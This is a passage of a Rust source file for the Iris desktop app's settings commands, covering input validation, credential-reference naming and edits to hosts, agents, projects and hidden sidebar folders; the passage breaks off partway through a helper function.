//! Settings commands for hosts, gateway access tokens, agents and projects.
//!
//! The editing rules live in plain functions over `IrisConfig` so they can be tested without a
//! running app. The Tauri commands at the bottom only load, apply, save and announce the change.
//! Access tokens are written to the OS credential store here and are never returned to the webview.

use crate::bridge_plugin::{extract_bridge_probe, ProfileBridgeProbe};
use crate::config::{
    read_config, save_config, AgentConfig, ConfigError, HiddenProject, HostConfig,
    HostTransportMode, IrisConfig, ProjectConfig, SessionConnection,
};
use crate::deploy::{is_local_base_url, resolve_hermes_home};
use crate::gateway::{find_matching_project, NormalizedSession};
use crate::gateway_answers::{read_json_body, MAX_HEALTH_BYTES};
use crate::private_files::lock_for_change;
use crate::secrets::SecretStore;
use crate::session_link::hermes_candidates;
use crate::session_link::ticket_client::{
    parse_attach_verdict, parse_probe, parse_remote_socket_ticket, parse_serve_hello,
    parse_ticket_reply, remote_ws_url_from_base_url, remote_wss_connect_target, AttachVerdict,
    HelloVerdict, ProbeOutcome, TicketReply, MAX_TICKET_LINE_BYTES, REMOTE_CONNECT_TIMEOUT,
    REMOTE_SOCKET_TICKET_PATH, SERVICE_SESSION_NOT_RUNNING, SESSION_TOKEN_HEADER,
};
use crate::AppState;
use futures_util::{SinkExt, StreamExt};
use reqwest::header::AUTHORIZATION;
use reqwest::{Client, Method, StatusCode, Url};
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use std::io::{BufRead, BufReader, Read, Write};
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::{mpsc, RwLock};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};
use tokio_tungstenite::tungstenite::client::IntoClientRequest;
use tokio_tungstenite::tungstenite::http::HeaderValue;
use tokio_tungstenite::tungstenite::{Error as WsError, Message as WsMessage};
use crate::IrisState as State;

#[cfg(windows)]
const CREATE_NO_WINDOW: u32 = 0x0800_0000;

/// Emitted with the complete new configuration after every successful settings change.
pub const CONFIG_CHANGED_EVENT: &str = "iris://config-changed";

pub const MIN_RESTART_TIMEOUT_SECS: u64 = 30;
pub const MAX_RESTART_TIMEOUT_SECS: u64 = 3600;
const MAX_NAME_CHARS: usize = 60;
const MAX_PROFILE_CHARS: usize = 64;
/// The address is part of the name a token is stored under, which credential stores limit.
const MAX_BASE_URL_BYTES: usize = 400;

// --- Errors ---------------------------------------------------------------------------------

#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
pub struct FieldError {
    pub field: String,
    pub message: String,
}

/// Error returned to the settings UI. `fields` carries messages to show next to a form field.
#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
pub struct SettingsError {
    pub message: String,
    pub fields: Vec<FieldError>,
}

impl SettingsError {
    pub fn general(message: impl Into<String>) -> Self {
        Self {
            message: message.into(),
            fields: Vec::new(),
        }
    }

    pub fn field(field: &str, message: impl Into<String>) -> Self {
        let message = message.into();
        Self {
            message: message.clone(),
            fields: vec![FieldError {
                field: field.to_string(),
                message,
            }],
        }
    }

    fn from_fields(fields: Vec<FieldError>) -> Self {
        Self {
            message: fields
                .first()
                .map(|f| f.message.clone())
                .unwrap_or_else(|| "Some values are not valid.".to_string()),
            fields,
        }
    }
}

fn push_field(errors: &mut Vec<FieldError>, field: &str, message: impl Into<String>) {
    errors.push(FieldError {
        field: field.to_string(),
        message: message.into(),
    });
}

// --- Inputs ---------------------------------------------------------------------------------

#[derive(Debug, Clone, Default, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct HostInput {
    pub name: String,
    pub base_url: String,
    #[serde(default)]
    pub hermes_home: Option<String>,
    #[serde(default)]
    pub gateway_restart_command: Option<String>,
    #[serde(default)]
    pub gateway_restart_timeout_secs: Option<u64>,
    /// `auto` or `api`; anything else is `auto`.
    #[serde(default)]
    pub session_connection: Option<String>,
}

#[derive(Debug, Clone, Default, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct AgentInput {
    pub name: String,
    pub color: String,
    pub host_id: String,
    #[serde(default)]
    pub profile: Option<String>,
    #[serde(default)]
    pub default_project: Option<String>,
}

#[derive(Debug, Clone, Default, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ProjectInput {
    pub name: String,
    pub path: String,
    /// The agent new sessions in this project start on; unset leaves the choice to Iris.
    #[serde(default)]
    pub default_agent_id: Option<String>,
}

/// What to do with the agents of a host that is being removed.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum HostAgentsDisposition {
    /// Refuse to remove a host that still has agents.
    Block,
    /// Remove the host's agents together with it.
    Remove,
    /// Move the host's agents to another host.
    Reassign(String),
}

/// What to do with agents whose default project is the project being removed.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum DefaultProjectDisposition {
    Clear,
    /// Point those agents at another configured project (by project id).
    Reassign(String),
}

// --- Small helpers --------------------------------------------------------------------------

fn clean_optional(value: Option<&str>) -> Option<String> {
    value
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(ToString::to_string)
}

/// Whether a host edit leaves alone the two settings that decide what runs on this
/// computer and where files are written: the gateway restart command (a shell command)
/// and the Hermes folder. `stored` is the host as saved, or `None` for a new host.
///
/// The web server asks this before a browser's edit is accepted, in the desktop app and in
/// `iris-web`: a browser can do a great deal, but it must not be able to give Iris a command
/// to run.
pub fn keeps_computer_only_host_settings(stored: Option<&HostConfig>, input: &HostInput) -> bool {
    let saved = |field: fn(&HostConfig) -> &Option<String>| stored.and_then(|host| clean_optional(field(host).as_deref()));
    clean_optional(input.gateway_restart_command.as_deref()) == saved(|host| &host.gateway_restart_command)
        && clean_optional(input.hermes_home.as_deref()) == saved(|host| &host.hermes_home)
}

pub fn normalize_path_key(raw: &str) -> String {
    raw.trim()
        .replace('\\', "/")
        .trim_end_matches('/')
        .to_lowercase()
}

/// Sidebar project group key for a project name (see `ui.projectOrder`).
pub fn project_order_key(name: &str) -> String {
    name.trim().to_lowercase()
}

fn folder_basename(path: &str) -> String {
    let cleaned = path.trim().replace('\\', "/");
    cleaned
        .trim_end_matches('/')
        .rsplit('/')
        .find(|part| !part.is_empty())
        .unwrap_or(path.trim())
        .to_string()
}

fn slugify(name: &str) -> String {
    let mut slug = String::new();
    for c in name.trim().chars() {
        if c.is_ascii_alphanumeric() {
            slug.push(c.to_ascii_lowercase());
        } else if !slug.ends_with('-') {
            slug.push('-');
        }
    }
    let trimmed: String = slug.trim_matches('-').chars().take(40).collect();
    trimmed.trim_matches('-').to_string()
}

/// Generate an id from a display name that does not collide with `taken`.
/// Ids are assigned once and never change when the item is renamed.
pub fn unique_id(name: &str, fallback: &str, taken: &[&str]) -> String {
    let base = match slugify(name) {
        s if s.is_empty() => fallback.to_string(),
        s => s,
    };
    if !taken.contains(&base.as_str()) {
        return base;
    }
    (2u32..)
        .map(|n| format!("{base}-{n}"))
        .find(|candidate| !taken.contains(&candidate.as_str()))
        .expect("an unused id exists")
}

/// Validate a gateway base URL and return it trimmed, without a trailing slash.
pub fn validate_base_url(raw: &str) -> Result<String, String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return Err("Enter the gateway address, for example http://127.0.0.1:8642.".to_string());
    }
    if trimmed.len() > MAX_BASE_URL_BYTES {
        return Err("The address is too long.".to_string());
    }
    let needs_scheme = "Enter a full address that starts with http:// or https://.";
    let url = Url::parse(trimmed).map_err(|_| needs_scheme.to_string())?;
    if !matches!(url.scheme(), "http" | "https") {
        return Err(needs_scheme.to_string());
    }
    if url.host_str().map(str::is_empty).unwrap_or(true) {
        return Err("The address is missing a host name.".to_string());
    }
    if !url.username().is_empty() || url.password().is_some() {
        return Err(
            "Do not put a user name or password in the address. Use the access token instead."
                .to_string(),
        );
    }
    if url.query().is_some() || url.fragment().is_some() {
        return Err("The address cannot contain a query string or fragment.".to_string());
    }
    Ok(trimmed.trim_end_matches('/').to_string())
}

/// An address in the one form that all its spellings share, so letter case, a default port or a
/// trailing slash make no difference.
fn canonical_address(base_url: &str) -> String {
    let trimmed = base_url.trim();
    Url::parse(trimmed)
        .map(|url| url.to_string())
        .unwrap_or_else(|_| trimmed.to_string())
        .trim_end_matches('/')
        .to_string()
}

/// The name a host's token is stored under. It holds the address, because a token belongs to
/// the address it was entered for: a host with another address has another name, under which
/// nothing is stored, in every credential store this configuration is used with.
fn host_secret_ref(host_id: &str, base_url: &str) -> String {
    format!("iris:host:{host_id}@{}", canonical_address(base_url))
}

/// Gives a host whose address was edited in the config file a new token reference, as an edit in
/// Settings does. References from before they named an address cannot be checked. Returns whether
/// anything changed.
pub(crate) fn part_moved_hosts_from_tokens(hosts: &mut [HostConfig]) -> bool {
    let mut changed = false;
    for host in hosts {
        let named = host
            .secret_ref
            .strip_prefix("iris:host:")
            .and_then(|rest| rest.split_once('@'))
            .map(|(_, address)| address)
            .filter(|address| address.contains("://"));
        if named.is_some_and(|address| address != canonical_address(&host.base_url)) {
            host.secret_ref = host_secret_ref(&host.id, &host.base_url);
            changed = true;
        }
    }
    changed
}

fn normalize_color(raw: &str) -> Option<String> {
    let hex = raw.trim().strip_prefix('#')?;
    if !hex.chars().all(|c| c.is_ascii_hexdigit()) {
        return None;
    }
    match hex.len() {
        6 => Some(format!("#{}", hex.to_lowercase())),
        3 => Some(format!(
            "#{}",
            hex.chars()
                .flat_map(|c| [c.to_ascii_lowercase(), c.to_ascii_lowercase()])
                .collect::<String>()
        )),
        _ => None,
    }
}

fn validate_name(errors: &mut Vec<FieldError>, raw: &str) -> String {
    let name = raw.trim().to_string();
    if name.is_empty() {
        push_field(errors, "name", "Enter a name.");
    } else if name.chars().count() > MAX_NAME_CHARS {
        push_field(
            errors,
            "name",
            format!("Use a name of at most {MAX_NAME_CHARS} characters."),
        );
    }
    name
}

// --- Hosts ----------------------------------------------------------------------------------

struct CleanHost {
    name: String,
    base_url: String,
    hermes_home: Option<String>,
    gateway_restart_command: Option<String>,
    gateway_restart_timeout_secs: Option<u64>,
    session_connection: SessionConnection,
}

fn clean_host_input(
    cfg: &IrisConfig,
    editing_id: Option<&str>,
    input: &HostInput,
) -> Result<CleanHost, SettingsError> {
    let mut errors = Vec::new();
    let name = validate_name(&mut errors, &input.name);
    let others = || cfg.hosts.iter().filter(|h| Some(h.id.as_str()) != editing_id);

    if !name.is_empty() && others().any(|h| h.name.trim().eq_ignore_ascii_case(&name)) {
        push_field(&mut errors, "name", "Another host already uses this name.");
    }

    let base_url = match validate_base_url(&input.base_url) {
        Ok(url) => {
            if others().any(|h| h.base_url.trim_end_matches('/').eq_ignore_ascii_case(&url)) {
                push_field(&mut errors, "baseUrl", "Another host already uses this address.");
            }
            url
        }
        Err(message) => {
            push_field(&mut errors, "baseUrl", message);
            String::new()
        }
    };

    if let Some(secs) = input.gateway_restart_timeout_secs {
        if !(MIN_RESTART_TIMEOUT_SECS..=MAX_RESTART_TIMEOUT_SECS).contains(&secs) {
            push_field(
                &mut errors,
                "gatewayRestartTimeoutSecs",
                format!(
                    "Enter a time between {MIN_RESTART_TIMEOUT_SECS} and {MAX_RESTART_TIMEOUT_SECS} seconds, or leave it empty for the default."
                ),
            );
        }
    }

    let session_connection = input
        .session_connection
        .as_deref()
        .map(SessionConnection::parse)
        .unwrap_or(SessionConnection::Auto);

    if session_connection == SessionConnection::Native
        && !base_url.is_empty()
        && !is_local_base_url(&base_url)
        && !base_url.to_ascii_lowercase().starts_with("https://")
    {
        push_field(
            &mut errors,
            "baseUrl",
            "Remote native gateway connections require an https:// address.",
        );
    }

    if !errors.is_empty() {
        return Err(SettingsError::from_fields(errors));
    }
    Ok(CleanHost {
        name,
        base_url,
        hermes_home: clean_optional(input.hermes_home.as_deref()),
        gateway_restart_command: clean_optional(input.gateway_restart_command.as_deref()),
        gateway_restart_timeout_secs: input.gateway_restart_timeout_secs,
        session_connection,
    })
}

/// Add a host and return its generated id.
pub fn create_host(cfg: &mut IrisConfig, input: &HostInput) -> Result<String, SettingsError> {
    let clean = clean_host_input(cfg, None, input)?;
    let taken: Vec<&str> = cfg.hosts.iter().map(|h| h.id.as_str()).collect();
    let id = unique_id(&clean.name, "host", &taken);
    cfg.hosts.push(HostConfig {
        secret_ref: host_secret_ref(&id, &clean.base_url),
        id: id.clone(),
        name: clean.name,
        base_url: clean.base_url,
        hermes_home: clean.hermes_home,
        gateway_restart_command: clean.gateway_restart_command,
        gateway_restart_timeout_secs: clean.gateway_restart_timeout_secs,
        session_connection: clean.session_connection,
    });
    Ok(id)
}

/// Edit a host in place. Its id never changes. Its credential reference changes with the address
/// only, `env:` references included, so a token is never sent to an address it was not given for.
pub fn update_host(
    cfg: &mut IrisConfig,
    host_id: &str,
    input: &HostInput,
) -> Result<(), SettingsError> {
    if !cfg.hosts.iter().any(|h| h.id == host_id) {
        return Err(SettingsError::general("This host no longer exists."));
    }
    let clean = clean_host_input(cfg, Some(host_id), input)?;
    let host = cfg
        .hosts
        .iter_mut()
        .find(|h| h.id == host_id)
        .expect("host checked above");
    if canonical_address(&host.base_url) != canonical_address(&clean.base_url) {
        host.secret_ref = host_secret_ref(host_id, &clean.base_url);
    }
    host.name = clean.name;
    host.base_url = clean.base_url;
    host.hermes_home = clean.hermes_home;
    host.gateway_restart_command = clean.gateway_restart_command;
    host.gateway_restart_timeout_secs = clean.gateway_restart_timeout_secs;
    host.session_connection = clean.session_connection;
    Ok(())
}

fn profile_key(profile: Option<&str>) -> String {
    profile.map(str::trim).unwrap_or("").to_string()
}

/// Remove a host. Agents that reference it are removed or moved according to `agents`;
/// with `Block` the removal is refused while any agent still references the host.
pub fn remove_host(
    cfg: &mut IrisConfig,
    host_id: &str,
    agents: &HostAgentsDisposition,
) -> Result<HostConfig, SettingsError> {
    let Some(index) = cfg.hosts.iter().position(|h| h.id == host_id) else {
        return Err(SettingsError::general("This host no longer exists."));
    };
    let dependents: Vec<String> = cfg
        .agents
        .iter()
        .filter(|a| a.host_id == host_id)
        .map(|a| a.name.clone())
        .collect();

    if !dependents.is_empty() {
        match agents {
            HostAgentsDisposition::Block => {
                return Err(SettingsError::general(format!(
                    "This host is used by {}: {}. Move or remove those agents first.",
                    plural(dependents.len(), "agent"),
                    dependents.join(", ")
                )));
            }
            HostAgentsDisposition::Remove => {
                cfg.agents.retain(|a| a.host_id != host_id);
                let agents = &cfg.agents;
                cfg.ui.agent_order.retain(|id| agents.iter().any(|a| &a.id == id));
                for project in cfg.projects.iter_mut() {
                    if let Some(agent_id) = project.default_agent_id.as_deref() {
                        if !agents.iter().any(|a| a.id == agent_id) {
                            project.default_agent_id = None;
                        }
                    }
                }
            }
            HostAgentsDisposition::Reassign(target_id) => {
                if target_id == host_id {
                    return Err(SettingsError::field(
                        "reassignTo",
                        "Choose a different host to move the agents to.",
                    ));
                }
                let Some(target) = cfg.hosts.iter().find(|h| &h.id == target_id) else {
                    return Err(SettingsError::field(
                        "reassignTo",
                        "The host to move the agents to no longer exists.",
                    ));
                };
                let target_name = target.name.clone();
                for moving in cfg.agents.iter().filter(|a| a.host_id == host_id) {
                    if let Some(existing) = cfg.agents.iter().find(|a| {
                        &a.host_id == target_id
                            && profile_key(a.profile.as_deref())
                                == profile_key(moving.profile.as_deref())
                    }) {
                        return Err(SettingsError::field(
                            "reassignTo",
                            format!(
                                "Agent \"{}\" would use the same profile on {} as agent \"{}\". Change or remove one of them first.",
                                moving.name, target_name, existing.name
                            ),
                        ));
                    }
                }
                for agent in cfg.agents.iter_mut().filter(|a| a.host_id == host_id) {
                    agent.host_id = target_id.clone();
                }
            }
        }
    }

    // Its hidden folders go with it, or along with its agents to the other host.
    let hidden = std::mem::take(&mut cfg.ui.hidden_projects);
    for mut entry in hidden {
        if entry.host_id.as_deref() == Some(host_id) {
            match agents {
                HostAgentsDisposition::Reassign(target) => entry.host_id = Some(target.clone()),
                _ => continue,
            }
        }
        push_hidden(cfg, entry);
    }

    Ok(cfg.hosts.remove(index))
}

fn plural(count: usize, noun: &str) -> String {
    if count == 1 {
        format!("1 {noun}")
    } else {
        format!("{count} {noun}s")
    }
}

// --- Agents ---------------------------------------------------------------------------------

struct CleanAgent {
    name: String,
    color: String,
    host_id: String,
    profile: Option<String>,
    default_project: Option<String>,
}

fn clean_agent_input(
    cfg: &IrisConfig,
    editing_id: Option<&str>,
    input: &AgentInput,
) -> Result<CleanAgent, SettingsError> {
    let mut errors = Vec::new();
    let name = validate_name(&mut errors, &input.name);

    let color = normalize_color(&input.color).unwrap_or_else(|| {
        push_field(
            &mut errors,
            "color",
            "Enter a color as a hex value such as #6366f1.",
        );
        String::new()
    });

    let host_id = input.host_id.trim().to_string();
    let host_exists = cfg.hosts.iter().any(|h| h.id == host_id);
    if !host_exists {
        push_field(&mut errors, "hostId", "Choose a host for this agent.");
    }

    let profile = clean_optional(input.profile.as_deref());
    let mut profile_ok = true;
    if let Some(p) = &profile {
        // It becomes a segment of a URL and a folder name.
        if matches!(p.as_str(), "." | "..")
            || p.chars().count() > MAX_PROFILE_CHARS
            || !p
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'))
        {
            profile_ok = false;
            push_field(
                &mut errors,
                "profile",
                "A profile name can contain letters, digits, hyphens, underscores and dots only.",
            );
        }
    }
    if host_exists && profile_ok {
        if let Some(existing) = cfg.agents.iter().find(|a| {
            Some(a.id.as_str()) != editing_id
                && a.host_id == host_id
                && profile_key(a.profile.as_deref()) == profile_key(profile.as_deref())
        }) {
            push_field(
                &mut errors,
                "profile",
                format!(
                    "Agent \"{}\" already uses this host and profile.",
                    existing.name
                ),
            );
        }
    }

    if !errors.is_empty() {
        return Err(SettingsError::from_fields(errors));
    }
    Ok(CleanAgent {
        name,
        color,
        host_id,
        profile,
        default_project: clean_optional(input.default_project.as_deref()),
    })
}

/// Add an agent and return its generated id.
pub fn create_agent(cfg: &mut IrisConfig, input: &AgentInput) -> Result<String, SettingsError> {
    let clean = clean_agent_input(cfg, None, input)?;
    let taken: Vec<&str> = cfg.agents.iter().map(|a| a.id.as_str()).collect();
    let id = unique_id(&clean.name, "agent", &taken);
    cfg.agents.push(AgentConfig {
        id: id.clone(),
        host_id: clean.host_id,
        profile: clean.profile,
        name: clean.name,
        color: clean.color,
        default_project: clean.default_project,
    });
    Ok(id)
}

pub fn update_agent(
    cfg: &mut IrisConfig,
    agent_id: &str,
    input: &AgentInput,
) -> Result<(), SettingsError> {
    if !cfg.agents.iter().any(|a| a.id == agent_id) {
        return Err(SettingsError::general("This agent no longer exists."));
    }
    let clean = clean_agent_input(cfg, Some(agent_id), input)?;
    let agent = cfg
        .agents
        .iter_mut()
        .find(|a| a.id == agent_id)
        .expect("agent checked above");
    agent.name = clean.name;
    agent.color = clean.color;
    agent.host_id = clean.host_id;
    agent.profile = clean.profile;
    agent.default_project = clean.default_project;
    Ok(())
}

/// Remove an agent from Iris. Its sessions stay on the gateway. Projects that named it as their
/// default agent go back to the automatic choice.
pub fn remove_agent(cfg: &mut IrisConfig, agent_id: &str) -> Result<AgentConfig, SettingsError> {
    let Some(index) = cfg.agents.iter().position(|a| a.id == agent_id) else {
        return Err(SettingsError::general("This agent no longer exists."));
    };
    for project in cfg.projects.iter_mut() {
        if project.default_agent_id.as_deref() == Some(agent_id) {
            project.default_agent_id = None;
        }
    }
    cfg.ui.agent_order.retain(|id| id != agent_id);
    Ok(cfg.agents.remove(index))
}

// --- Projects -------------------------------------------------------------------------------

struct CleanProject {
    name: String,
    path: String,
    default_agent_id: Option<String>,
}

fn clean_project_input(
    cfg: &IrisConfig,
    editing_id: Option<&str>,
    input: &ProjectInput,
) -> Result<CleanProject, SettingsError> {
    let mut errors = Vec::new();
    let path = input.path.trim().to_string();
    let others = || {
        cfg.projects
            .iter()
            .filter(|p| Some(p.id.as_str()) != editing_id)
    };

    if path.is_empty() {
        push_field(
            &mut errors,
            "path",
            "Enter the project folder as it is on the gateway host.",
        );
    } else if let Some(existing) =
        others().find(|p| normalize_path_key(&p.path) == normalize_path_key(&path))
    {
        push_field(
            &mut errors,
            "path",
            format!("Project \"{}\" already uses this folder.", existing.name),
        );
    }

    let mut name = input.name.trim().to_string();
    if name.is_empty() && !path.is_empty() {
        name = folder_basename(&path);
    }
    if name.is_empty() {
        push_field(&mut errors, "name", "Enter a name.");
    } else if name.chars().count() > MAX_NAME_CHARS {
        push_field(
            &mut errors,
            "name",
            format!("Use a name of at most {MAX_NAME_CHARS} characters."),
        );
    } else if others().any(|p| project_order_key(&p.name) == project_order_key(&name)) {
        push_field(&mut errors, "name", "Another project already uses this name.");
    }

    let default_agent_id = clean_optional(input.default_agent_id.as_deref());
    if let Some(agent_id) = default_agent_id.as_deref() {
        if !cfg.agents.iter().any(|a| a.id == agent_id) {
            push_field(&mut errors, "defaultAgentId", "This agent no longer exists.");
        }
    }

    if !errors.is_empty() {
        return Err(SettingsError::from_fields(errors));
    }
    Ok(CleanProject {
        name,
        path,
        default_agent_id,
    })
}

/// Add a project and return its generated id.
pub fn create_project(
    cfg: &mut IrisConfig,
    input: &ProjectInput,
) -> Result<String, SettingsError> {
    let clean = clean_project_input(cfg, None, input)?;
    let taken: Vec<&str> = cfg.projects.iter().map(|p| p.id.as_str()).collect();
    let id = unique_id(&clean.name, "project", &taken);
    cfg.projects.push(ProjectConfig {
        id: id.clone(),
        name: clean.name,
        path: clean.path.clone(),
        default_agent_id: clean.default_agent_id,
    });
    unhide_folder(cfg, &clean.path);
    Ok(id)
}

/// Where a file below the folder `old_key` (a `normalize_path_key`) is once that folder is
/// `new_folder`; `None` for a file somewhere else.
fn moved_path(path: &str, old_key: &str, new_folder: &str) -> Option<String> {
    let path = path.replace('\\', "/");
    let depth = old_key.split('/').count();
    let (cut, _) = path.match_indices('/').nth(depth - 1)?;
    (normalize_path_key(&path[..cut]) == old_key)
        .then(|| format!("{}{}", new_folder.trim_end_matches(['/', '\\']), &path[cut..]))
}

/// Edit a project. A new name carries its place in the saved sidebar order with it, and a new
/// folder is followed by every agent that had the old folder as its default project.
pub fn update_project(
    cfg: &mut IrisConfig,
    project_id: &str,
    input: &ProjectInput,
) -> Result<(), SettingsError> {
    let Some(current) = cfg.projects.iter().find(|p| p.id == project_id).cloned() else {
        return Err(SettingsError::general("This project no longer exists."));
    };
    let clean = clean_project_input(cfg, Some(project_id), input)?;

    let old_key = project_order_key(&current.name);
    let new_key = project_order_key(&clean.name);
    if old_key != new_key {
        let already_listed = cfg.ui.project_order.contains(&new_key);
        let mut next = Vec::with_capacity(cfg.ui.project_order.len());
        for key in cfg.ui.project_order.drain(..) {
            if key != old_key {
                next.push(key);
            } else if !already_listed {
                next.push(new_key.clone());
            }
        }
        cfg.ui.project_order = next;
    }

    let old_path = normalize_path_key(&current.path);
    if old_path != normalize_path_key(&clean.path) {
        for agent in cfg.agents.iter_mut() {
            if agent
                .default_project
                .as_deref()
                .is_some_and(|p| normalize_path_key(p) == old_path)
            {
                agent.default_project = Some(clean.path.clone());
            }
        }
        for request in cfg.ui.saved_requests.iter_mut() {
            if request
                .project_path
                .as_deref()
                .is_some_and(|p| normalize_path_key(p) == old_path)
            {
                request.project_path = Some(clean.path.clone());
            }
        }
        for pin in cfg.ui.project_pins.iter_mut() {
            if normalize_path_key(&pin.project_path) == old_path {
                pin.project_path = clean.path.clone();
                if let Some(moved) = moved_path(&pin.path, &old_path, &clean.path) {
                    pin.path = moved;
                }
            }
        }
        unhide_folder(cfg, &clean.path);
    }

    let project = cfg
        .projects
        .iter_mut()
        .find(|p| p.id == project_id)
        .expect("project checked above");
    project.name = clean.name;
    project.path = clean.path;
    project.default_agent_id = clean.default_agent_id;
    Ok(())
}

/// Remove a project, clear or reassign the default project of agents that pointed at its folder,
/// drop it from the saved sidebar project order and hide its folder. Without the last step its
/// sessions would bring the heading straight back under the folder's name.
pub fn remove_project(
    cfg: &mut IrisConfig,
    project_id: &str,
    default_project: &DefaultProjectDisposition,
) -> Result<ProjectConfig, SettingsError> {
    let Some(index) = cfg.projects.iter().position(|p| p.id == project_id) else {
        return Err(SettingsError::general("This project no longer exists."));
    };

    let replacement = match default_project {
        DefaultProjectDisposition::Clear => None,
        DefaultProjectDisposition::Reassign(target_id) => {
            if target_id == project_id {
                return Err(SettingsError::field(
                    "reassignTo",
                    "Choose a different project.",
                ));
            }
            let Some(target) = cfg.projects.iter().find(|p| &p.id == target_id) else {
                return Err(SettingsError::field(
                    "reassignTo",
                    "The project to switch to no longer exists.",
                ));
            };
            Some(target.path.clone())
        }
    };

    let removed = cfg.projects.remove(index);
    let removed_path = normalize_path_key(&removed.path);
    for agent in cfg.agents.iter_mut() {
        if agent
            .default_project
            .as_deref()
            .is_some_and(|p| normalize_path_key(p) == removed_path)
        {
            agent.default_project = replacement.clone();
        }
    }

    let key = project_order_key(&removed.name);
    cfg.ui.project_order.retain(|k| k != &key);
    push_hidden(
        cfg,
        HiddenProject {
            name: removed.name.clone(),
            path: removed.path.clone(),
            host_id: None,
            hidden_at: now_secs(),
        },
    );
    Ok(removed)
}

// --- Folders hidden from the project-grouped sidebar list -----------------------------------
//
// `src/lib/hiddenProjects.ts` holds the same rule for which session an entry hides.

fn now_secs() -> i64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs() as i64)
        .unwrap_or(0)
}

fn is_hidden_entry(entry: &HiddenProject, path: &str, host_id: Option<&str>) -> bool {
    entry.host_id.as_deref() == host_id && normalize_path_key(&entry.path) == normalize_path_key(path)
}

/// Add an entry, replacing the one for the same folder.
fn push_hidden(cfg: &mut IrisConfig, entry: HiddenProject) {
    cfg.ui
        .hidden_projects
        .retain(|e| !is_hidden_entry(e, &entry.path, entry.host_id.as_deref()));
    cfg.ui.hidden_projects.push(entry);
}

/// The folder is a project now, so nothing about it stays hidden.
fn unhide_folder(cfg: &mut IrisConfig, path: &str) {
    let key = normalize_path_key(path);
    cfg.ui
        .hidden_projects
        .retain(|e| normalize_path_key(&e.path) != key);
}

/// Hide folders Iris only knows from their sessions, each on its own host.
pub fn hide_folders(cfg: &mut IrisConfig, folders: &[HiddenProject]) -> Result<(), SettingsError> {
    for folder in folders {
        let path = folder.path.trim();
        let host_id = clean_optional(folder.host_id.as_deref());
        if path.is_empty() || !cfg.hosts.iter().any(|h| Some(&h.id) == host_id.as_ref()) {
            return Err(SettingsError::general("This project's folder is not known, so it cannot be hidden."));
        }
        let name = match folder.name.trim() {
            "" => folder_basename(path),
            name => name.to_string(),
        };
        push_hidden(
            cfg,
            HiddenProject {
                name,
                path: path.to_string(),
                host_id,
                hidden_at: now_secs(),
            },
        );
    }
    Ok(())
}

/// Bring a hidden folder back. A removed project is configured again under its old name, so it
/// returns even when it has no sessions; if another project took the name, only its sessions
/// return, under the folder's name.
pub fn restore_hidden(cfg: &mut IrisConfig, path: &str, host_id: Option<&str>) -> Result<(), SettingsError> {
    let Some(index) = cfg
        .ui
        .hidden_projects
        .iter()
        .position(|e| is_hidden_entry(e, path, host_id))
    else {
        return Err(SettingsError::general("This project is no longer hidden."));
    };
    let entry = cfg.ui.hidden_projects.remove(index);
    let name_taken = cfg
        .projects
        .iter()
        .any(|p| project_order_key(&p.name) == project_order_key(&entry.name));
    if entry.host_id.is_none() && !name_taken {
        create_project(
            cfg,
            &ProjectInput {
                name: entry.name,
                path: entry.path,
                default_agent_id: None,
            },
        )?;
    }
    Ok(())
}

/// Whether `entry` keeps a session out of the project-grouped list.
fn hides_session(
    cfg: &IrisConfig,
    entry: &HiddenProject,
    host_id: &str,
    cwd: Option<&str>,
    folder: &str,
) -> bool {
    let hidden = normalize_path_key(&entry.path);
    let configured = cwd
        .and_then(|c| find_matching_project(c, cfg))
        .or_else(|| find_matching_project(folder, cfg));
    if let Some(host) = entry.host_id.as_deref() {
        return configured.is_none() && host == host_id && normalize_path_key(folder) == hidden;
    }
    let within = |path: &str| {
        let key = normalize_path_key(path);
        key == hidden || key.starts_with(&format!("{hidden}/"))
    };
    (cwd.is_some_and(within) || within(folder))
        && configured.is_none_or(|p| normalize_path_key(&p.path).len() < hidden.len())
}

/// Bring back the folder a new session was just started in. Returns whether anything changed.
pub fn unhide_started_session(cfg: &mut IrisConfig, session: &NormalizedSession) -> bool {
    let filled = |value: &Option<String>| clean_optional(value.as_deref());
    let cwd = filled(&session.cwd);
    let default_folder = cfg
        .agents
        .iter()
        .find(|a| a.id == session.agent_id)
        .and_then(|a| filled(&a.default_project));
    let Some(folder) = filled(&session.git_repo_root).or_else(|| cwd.clone()).or(default_folder) else {
        return false;
    };
    let kept: Vec<HiddenProject> = cfg
        .ui
        .hidden_projects
        .iter()
        .filter(|e| !hides_session(cfg, e, &session.host_id, cwd.as_deref(), &folder))
        .cloned()
        .collect();
    let changed = kept.len() != cfg.ui.hidden_projects.len();
    cfg.ui.hidden_projects = kept;
    changed
}

// --- Views sent to the webview --------------------------------------------------------------

#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct HostView {
    pub id: String,
    pub name: String,
    pub base_url: String,
    pub hermes_home: Option<String>,
    pub gateway_restart_command: Option<String>,
    pub gateway_restart_timeout_secs: Option<u64>,
    /// How conversations of this host's agents are run: `auto` or `api`.
    pub session_connection: SessionConnection,
    /// The address is a loopback address, so the gateway runs on this computer.
    pub is_local: bool,
    /// Whether an access token is stored. The token itself is never sent to the webview.
    pub token_set: bool,
    /// Name of the environment variable the token is read from, when the host is configured
    /// with an `env:` reference instead of the OS credential store.
    pub token_env_var: Option<String>,
    pub token_error: Option<String>,
}

#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct WorkspaceSnapshot {
    pub hosts: Vec<HostView>,
    pub agents: Vec<AgentConfig>,
    pub projects: Vec<ProjectConfig>,
}

fn env_var_of(secret_ref: &str) -> Option<String> {
    secret_ref
        .trim()
        .strip_prefix("env:")
